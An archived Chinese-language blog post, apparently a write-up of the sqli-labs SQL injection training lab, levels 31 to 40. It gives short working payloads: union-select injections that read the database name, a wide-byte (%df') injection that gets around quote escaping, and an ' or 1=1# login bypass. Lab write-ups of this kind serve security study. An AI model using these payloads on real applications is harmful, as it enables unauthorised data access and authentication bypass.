---
title: sqli-labs 31-40 Write Up
author: Li4n0
blog_name: Li4n0's NoteBook | 李安诺的学习笔记
blog_url: http://0n0.fun/
source_url: http://0n0.fun/post/2018/05/sqli-labs-31-40-write-up
published_at: '2018-05-01'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 'Less-31:'
license: 版权归原作者所有
content_hash: sha256:1322b13d66b84f69d4ef1ec55ab2d67c1f19223519567a7e8927347906dcc73f
---

> **原文标题**：sqli-labs 31-40 Write Up
> **作者 / 博客**：Li4n0（[Li4n0's NoteBook | 李安诺的学习笔记](http://0n0.fun/)）
> **原文链接**：<http://0n0.fun/post/2018/05/sqli-labs-31-40-write-up>
> **发布日期**：2018-05-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### Less-31:

看不透他在过滤些啥。。。感觉好像啥都没过滤

> id=-1")%20union%20select%201,2,database()%20%23

### Less-32:

宽字节

payload：

> id=-1%df%27%20union%20select%201,2,database()%20%23

### Less-33:

上面的 payload 依旧还可用。。。

### Less-34:

> uname=admin�' or 1=1#&passwd=admin

一个宽字节想考几遍。。。

### Less-35 — Less40:

没意思，都是重复的payload，不发了。
